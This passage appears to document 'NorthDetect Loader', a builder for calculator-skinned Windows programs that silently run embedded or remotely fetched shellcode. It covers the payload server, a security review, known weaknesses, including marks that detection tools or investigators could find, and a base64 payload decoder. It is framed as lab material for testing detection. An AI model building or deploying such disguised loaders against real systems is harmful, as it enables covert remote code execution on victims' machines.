| `GET /` | `{"name": "NorthDetect Loader reference endpoint", "payload_url": "/payload", "bytes": 296, "sha256": "8aa47dcf594680ceb9f7e68d8468065109f4b75388d884949a1568675a9b72b2"}` |
| `GET /payload` | `{"payload": "<the payload in base64>"}`; by default the 296 bytes of the demo payload |
| Any other path | Status 404 with `{"error": "not found"}` |

  Every answer is sent as `application/json; charset=utf-8` with its `Content-Length`. Every request, also the ones with 404, is logged with `build_loader.report()` (line 57) as `[INFO ] <client address> GET <path> <status>`, before the answer is sent. The handler's own `log_message` (line 64) does nothing, so nothing is written twice.
- `serve(host, port, payload)` (line 70): returns a `ThreadingHTTPServer` on `host:port` with that handler. The server is not started; the caller runs `serve_forever()`.
- `main(argv)` (line 75): reads `--lang` before argparse, makes standard output line-buffered (line 79), so the log also appears at once in a file, and takes `--host` (default `127.0.0.1`), `--port` (default 8000), `--payload file.bin` and `--lang`. With `--payload` the file must exist, or `[FAIL ] The payload file does not exist: <path>` is printed and the exit code is 2; without it `build_loader.demo_payload_bytes()` gives the demo payload. Then `serve()` makes the server, one start line is printed, `[ OK  ] Endpoint http://127.0.0.1:8000/payload serves 296 bytes. Ctrl+C stops it.`, and `serve_forever()` runs until Ctrl+C. The server is closed in `finally`, and the exit code is 0.

**Security note.** The endpoint has no check of who asks: everybody who reaches the port gets the payload. The default `--host 127.0.0.1` binds it to the machine itself; for a virtual machine on another host, `--host` must be the lab network's address of this machine, and then the endpoint should run in the isolated lab only, and be stopped after the test. The server speaks plain HTTP.

## Security review

What the code does to deserve trust, and where the trust ends:

| Where | What protects the user | Limit |
| --- | --- | --- |
| File name | Pattern of allowed characters, 40 characters, no device names | The folder of `--out` is not restricted |
| Skin | Must be one of three names | None open |
| Payload | The builder copies `src/payload_demo.h` as `payload.h` or writes the bytes of a payload file of one's own as a C array | **The content is never checked. Any bytes given are embedded and executed.** Build only with payloads you generated yourself and understand |
| Endpoint address (`--endpoint`) | Checked before anything is built: `http://` or `https://`, a host, a port that is a number, ASCII only, no whitespace, quotation marks or backslashes, at most 2048 characters. Cannot be combined with `--payload` or `--reference`. It is only the fallback of the program | The address only. What the endpoint answers is never checked by the builder |
| `endpoint.txt` | Read at every start, from the program's own folder; one line with an `http://` or `https://` address of ASCII characters, at most 2047 characters, or the fallback address is used. The program reads one file and writes nothing: `WriteFile` is not imported | **Whoever can write in the program's folder chooses the endpoint.** The address is not checked against anything, and a wrong address looks like no endpoint |
| The endpoint program's fetch | One `GET` with WinHTTP when the program starts; status 200 wanted, at most 16 MiB read, timeouts of 5, 5, 10 and 10 seconds; the User-Agent `NorthDetect Loader/0.2.0` is all that is sent; `https` with an untrusted certificate fails; a bad answer gives the demo payload of the file | **When an endpoint answers, it decides what runs behind the window.** The answer's content is never checked. Nothing that fails is reported to the user, and the program always runs a payload |
| `--reference` | Cannot be combined with a payload: `build()` refuses it | A reference version has no payload at all |
| Icon | Your own must exist; otherwise the skin's own icon is used, and it must exist | An invalid icon makes `windres` fail, which is reported |
| Manifest | Written by the builder from a validated name and the version | No input of its own |
| Compiler call | Argument list, no shell; fixed options | The compiler is the one first found on `PATH` |
| Temporary folder | Private to the user, removed after the build | Contains the payload header while the build runs |
| Menu commands, text, keys, clipboard | The user of the built program | Act on the text in the window and on the clipboard. No command reads or writes a file |
| Interface test | Reads the program file first and refuses one with payload bytes | Runs only against reference programs |

## Weaknesses that stay in this version

These are known and documented, and not changed, because the owner asked for a change of design only:

1. `CreateThread` can fail; the result is not checked. The window opens without a payload and nothing tells the user.
2. The thread's result (1 on failure) is never read. A failed payload is silent.
3. `main()` catches every exception around `gui()`. A programming error in the window is reported as "the window could not be opened".
4. The command line overwrites an existing output file without asking. The window asks.
5. The builder does not check what a payload is. A file named with `--payload` is embedded even if it is not shellcode. Naming a private file there puts its bytes into the built program. Whoever changes `src/payload_demo.h` does the same to every build without `--payload`. With `--endpoint` the program runs whatever the endpoint answers, every time it starts, and the demo payload when nothing answers; the program does not check who answers, and the request is plain HTTP unless the address starts with `https://`. The program then has `WINHTTP.dll` in its import table and the address as a UTF-16 string: two new marks for detection. Which name Defender gives it is not known: it was not run.
6. The menu commands are always enabled, also when there is nothing to undo, cut or copy. They then do nothing.
7. The scale factor is read once, when the program starts. A window moved to a screen with another scale keeps its first size.
8. The window class name `DecoyLoaderWindow` and the version information's block language (US English) are small marks that an investigator can find.
9. The builder's window, its dialogs and the error messages are in Swedish, and so are the built windows. The command line is English by default and Swedish with `--lang sv`.
10. The two demonstration programs ran once on Windows, by the owner on 2026-12-15: both opened Calculator; nothing else of that run was reported. They are no longer distributed: the builder still makes them, the package does not hold them. The payload tests have not been run on Windows. What passed on a GitHub Windows runner on 2026-12-15, run 49644721745, is 70 tests without the marker `payload`: the three reference programs, the three interface tests, the 20 decoder tests and the 14 tests of `endpoint.txt` among them. The look on a real screen and other DPI scales than 96 are not seen, for the calculator too.
11. The endpoint program has not been run anywhere: `Kalkylator.exe` never. The owner's two tests of the previous build on 2026-12-15 opened the window but no Calculator; the second time the reference endpoint was not running, and the cause of the first attempt is not established, because the program says nothing when the fetch fails. That build had no fallback; the fallback of 2026-12-16 has never run anywhere either: it follows from the source code. Reading `endpoint.txt` has not run on Windows either. The owner decided on 2026-12-15 that the endpoint program itself does not run on GitHub's runner; the workflow `windows-endpoint.yml` builds `Kalkylator.exe` there, without running it. So an endpoint on another machine, `https`, and the fetch against anything but the reference endpoint's answer format are not verified. The builder's window has no field for an endpoint; `--endpoint` is for the command line only.

## Part 7: `src/endpoint_decode.h`

228 lines of plain C, no Windows call, so they can be compiled and tested on Linux too. Only an endpoint program includes the file. Five functions:

### `json_read_string(text, length, position, out_length)` (line 19)

Reads the JSON string that starts at `text[*position]`, a quotation mark, and returns its characters in a new buffer: without the quotation marks and with the escapes resolved. `\"`, `\\` and `\/` become `"`, `\` and `/`. Every other escape, among them `\u`, gives `NULL`: the field shall hold base64, and base64 needs no escapes. A string without an end gives `NULL` too. The buffer starts at 32 bytes and doubles when needed. `*position` stands after the closing quotation mark.

### `json_string_field(text, length, key, out_length)` (line 69)

The value of the first key `key` on any level of the document. It walks from string to string: every string is read whole, so a key that stands inside another value is not taken for a key (line 74). After a string it skips whitespace and looks for a colon: with a colon the string was a key (line 86), without one it was a value and the walk goes on. For the wanted key, the next thing that is not whitespace must be a quotation mark (line 98): a number, `null` or a list as value gives `NULL`. For another key its value is skipped (line 95). The name of the key is compared with `memcmp`, so `Payload` is not `payload`. The file's own comment says what this is: a shortcut for the answers this lab gives, in `{"payload": "<base64>"}` form; upgrade to a real JSON parser if the answers get more complicated.

### `base64_value(c)` (line 107)

One base64 character to its six bits: `A` to `Z` 0 to 25, `a` to `z` 26 to 51, `0` to `9` 52 to 61, `+` 62, `/` 63, anything else -1.

### `base64_decode(text, length, out_length)` (line 130)

Turns the base64 text into bytes. Whitespace and line breaks are skipped (line 142). `=` sets `padded` (line 146): padding may be absent, but a character after the padding is refused (line 149). Any other character that is not base64 is refused (line 154). Four characters give three bytes (lines 159 to 162); what is left at the end gives one or two bytes, and one stray character is refused (line 167). Zero bytes at the end is refused (line 182): the result must have at least one byte. The buffer is `length / 4 * 3 + 4` bytes, always enough.

### `endpoint_address(text, length, out_length)` (line 197)

The address in `endpoint.txt`. `ENDPOINT_MAX_LENGTH` (line 196) is 2047. A UTF-8 byte order mark (`EF BB BF`) is skipped (line 199), and so is every byte up to a space at both ends (lines 204 and 208): spaces and line breaks around the address are allowed. What is left must have 1 to 2047 characters (line 211), start with `http://` or `https://` (lines 214 and 215), and hold only ASCII from `!` to `~`, checked character by character in the loop that starts on line 219: no space, no control character, no second line, nothing that is not ASCII. It returns a pointer into `text` and puts the length in `*out_length`, or `NULL`. It allocates nothing and writes nowhere; `endpoint_from_file()` in Part 2 makes the wide copy.

**Security note.** None of the five functions runs anything or writes anywhere. Their limits are the limits of the JSON reader above: they read exactly one field and refuse everything that is not plain base64. The bytes they return are run by `run_payload()` without any further check, so the endpoint decides what runs.
